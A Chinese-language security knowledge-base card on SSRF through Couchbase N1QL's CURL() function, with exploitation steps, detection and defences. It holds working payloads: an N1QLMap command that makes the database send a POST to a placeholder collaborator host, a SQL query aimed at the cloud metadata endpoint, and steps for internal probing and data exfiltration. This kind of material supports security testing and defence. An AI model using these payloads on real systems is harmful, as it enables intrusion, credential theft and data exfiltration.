---
id: web-generic-ssrf-couchbase-n1ql-curl-function
title: Couchbase N1QL cURL() 函数 SSRF：注入子查询内向任意 URL 发 HTTP 请求（OOB 验证），可用于内网与云元数据
type: scenario
domain: web
path: web/generic/ssrf
technique: couchbase-n1ql-curl-function-ssrf
tags:
- couchbase
- n1ql
- ssrf
- curl
- oob
- metadata
- nosql
- egress
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V982
  verified_at: '2026-11-20T23:43:17+08:00'
  notes: '已对照原文核对：N1QL cURL函数默认受限、靶场开启后经ENCODE_JSON子查询发起、N1QLMap --curl向Burp Collaborator发POST并收到X-N1QL-User-Agent: couchbase/n1ql/2.0.0-N1QL、可指定method/header/忽略证书、文中称可绕过IP限制与读取云元数据均一致；元数据读取为文中所述未在靶场实测，卡内已标注边界；无版本信息未设affected_versions；PoC未执行'
url: /docs/web/generic/ssrf/web-generic-ssrf-couchbase-n1ql-curl-function/
draft: false
kb_aliases:
- Couchbase SSRF
- N1QL CURL 函数
- N1QLMap --curl
- X-N1QL-User-Agent
- Couchbase 元数据 SSRF
- 数据库函数 SSRF
---

## 一句话结论

Couchbase 的 N1QL 内置 `CURL(url, options)`（cURL 功能的子集），在配置开启后可由数据库查询进程向任意 URL 发起 HTTP 请求；当存在 N1QL 注入或任意查询执行能力时，把 `CURL()` 嵌套进 `ENCODE_JSON` 子查询，就能让数据库服务端访问内网服务、绕过前端 IP 限制，或读取云元数据端点（如 `169.254.169.254`）中的敏感信息与临时凭证——靶场中以向 Burp Collaborator 发出的带 `X-N1QL-User-Agent: couchbase/n1ql/...` 的请求得到 OOB 验证。

## 原理

- **cURL 函数**：N1QL 提供 `CURL()` 函数用于从查询中发起 HTTP 请求，支持指定请求方法、HTTP 头、忽略证书校验等选项，响应内容可进入查询结果。该功能默认受限/需启用，靶场为演示 SSRF 才打开。
- **注入点如何升级为 SSRF**：普通 N1QL 注入（见 [[web-generic-sqli-couchbase-n1ql-union-boolean-extraction]]）允许攻击者构造子查询；把 `CURL('<url>', {...})` 放进 `ENCODE_JSON((SELECT ...))` 一类子查询后，数据库查询进程会代替攻击者发起请求。请求源是 Couchbase 服务端（不是 Web 前端），因此能绕过应用层的来源 IP 白名单、访问只有数据库主机可达的内网地址。
- **OOB 验证**：即使注入点没有回显，向攻击者控制/协作平台（Burp Collaborator、DNSLog 等）的 URL 发请求即可确认——收到的请求头包含 `X-N1QL-User-Agent: couchbase/n1ql/2.0.0-N1QL`，并带有 `Accept: */*`、`Content-Type: application/x-www-form-urlencoded` 等特征，证明请求由 Couchbase 查询引擎发出。
- **危害最大化**：可控制 method/header/body；若数据库运行在云主机/容器中，指向实例元数据服务（`http://169.254.169.254/...`）可读取实例信息、角色临时凭证等；指向内网管理接口（Couchbase REST 8091、其他服务）可做内网探测与横向；还可把查询结果拼入 URL/body 外带数据。
- **前置条件**：cURL 功能被开启（默认可能关闭，需管理员配置）；查询账号允许使用该函数；数据库主机能出网/可达目标地址。

## 触发条件

- 目标 Couchbase 部署启用了 N1QL `CURL()` 功能（非默认或特定配置下）。
- 攻击者具备 N1QL 注入点，或能以其他方式执行任意 N1QL 查询（如暴露的 Query 服务、默认口令、应用功能）。
- Couchbase 查询进程所在主机能访问目标 URL（出网到协作平台，或能到内网/元数据地址）。
- 仅用于授权测试；不得对非授权内网/元数据端点发起请求或外带真实凭据。

## 利用步骤

1. 按 N1QL 注入流程确认注入点与语法（单引号报错、`ENCODE_JSON`/`system:keyspaces` 指纹）。
2. 用 N1QLMap 的 `--curl` 参数向 Burp Collaborator/DNSLog 地址发请求：`--curl '<collaborator>/endpoint' "{'request':'POST','data':'data','header':['User-Agent: Agent Smith']}"`。
3. 在协作平台查看是否收到请求：若命中，响应头 `X-N1QL-User-Agent: couchbase/n1ql/2.0.0-N1QL` 可确认由 Couchbase 发起；记录源 IP（即数据库主机出口）。
4. 内网探测：把 URL 换成内网地址/端口（如 Couchbase REST `http://127.0.0.1:8091/`、其他管理端口），通过响应时间/返回内容或 OOB 请求判断可达性。
5. 云环境：尝试元数据地址（AWS/GCP/Azure/阿里云等各自的元数据 URL 与需要的头），读取实例元数据/角色凭证；仅在授权范围内验证到“可读取”为止，不外传真实凭据。
6. 数据外带：将查询结果编码进 URL 路径/查询串或 POST body，指向攻击者服务器，实现无回显下的数据带出。
7. 记录请求与响应证据，清理测试数据并报告；建议启用 egress 限制。

## PoC

```bash
# N1QLMap：让 Couchbase 向协作平台发 POST 请求
./n1qlMap.py http://target --request example_request.txt --keyword beer-sample \
  --curl 'https://<collaborator>.burpcollaborator.net/endpoint' \
  "{'request':'POST','data':'data','header':['User-Agent: Agent Smith']}"
```

协作平台收到的请求（证明源自 Couchbase）：

```http
POST /endpoint HTTP/1.1
Host: <collaborator>.burpcollaborator.net
User-Agent: Agent Smith
Accept: */*
X-N1QL-User-Agent: couchbase/n1ql/2.0.0-N1QL
Content-Length: 4
Content-Type: application/x-www-form-urlencoded

data
```

通用 N1QL 构造示意（具体函数签名/选项以目标 Couchbase 版本为准）：

```sql
SELECT ENCODE_JSON((SELECT CURL("http://169.254.169.254/latest/meta-data/",
  {"request":"GET","header":["Metadata-Flavor: Google"]})))
```

## 变体与关联

- **注入入口**：[[web-generic-sqli-couchbase-n1ql-union-boolean-extraction]]（N1QL 注入的识别、UNION 与布尔提取）。
- **其他数据库函数 SSRF/OOB**：Oracle `utl_http.request`/`HTTPURITYPE` 见 [[web-generic-sqli-oracle-utl-http-httpuritype-oob]]；MySQL `LOAD_FILE` UNC 与 xp_cmdshell ping 见 [[web-generic-sqli-dnslog-oob-exfiltration]]；MSSQL `fn_xe_file_target_read_file` UNC 见 [[web-generic-sqli-mssql-dns-oob-fn-xe-trace-file-unc]]。
- **云元数据利用**：[[cloud-metadata-ssrf-imdsv2-token-credential]]（IMDSv2 token 与临时凭证）、[[cloud-metadata-ueditor-catchimage-aliyun-ram-credential]]（阿里云 RAM 临时凭证）可对接本原语。
- **变体**：`CURL()` 也可用于读取内网 HTTP 服务的响应内容并回显到查询结果；若支持 `file://` 等协议（视版本），影响面更大；可结合 `ENCODE_JSON` 把多行结果压成单串。
- **边界**：功能默认关闭/受限时不可用；数据库主机无出网且不可达内网目标时仅能盲探；云元数据通常要求特定 Header 或仅从实例本地可达，需按环境调整。

## 检测与防御

- **检测**：N1QL 查询日志/审计出现 `CURL(`、`ENCODE_JSON((SELECT` 等异常嵌套；Couchbase 主机出现异常出站 HTTP 请求（目标为协作平台/元数据地址/内网管理端口），出站请求带 `X-N1QL-User-Agent`；应用接口出现 N1QL 注入特征（单引号、UNION、system 键空间）。
- **防御**：不需要时关闭 N1QL cURL 功能；对 Couchbase 主机做 egress 白名单/网络分段，禁止访问元数据地址与不必要的内网网段；查询账号最小权限，禁止普通业务账号使用 `CURL()`；修复 N1QL 拼接注入（参数化查询）；限制 Query/REST 端口暴露并启用认证；监控出站流量与 DNS 查询异常。
- **应急**：发现异常 `CURL()` 调用后禁用该功能、轮换查询账号与云实例临时凭证、排查数据库主机出站连接与内网访问记录，修复注入入口并审计受影响数据。
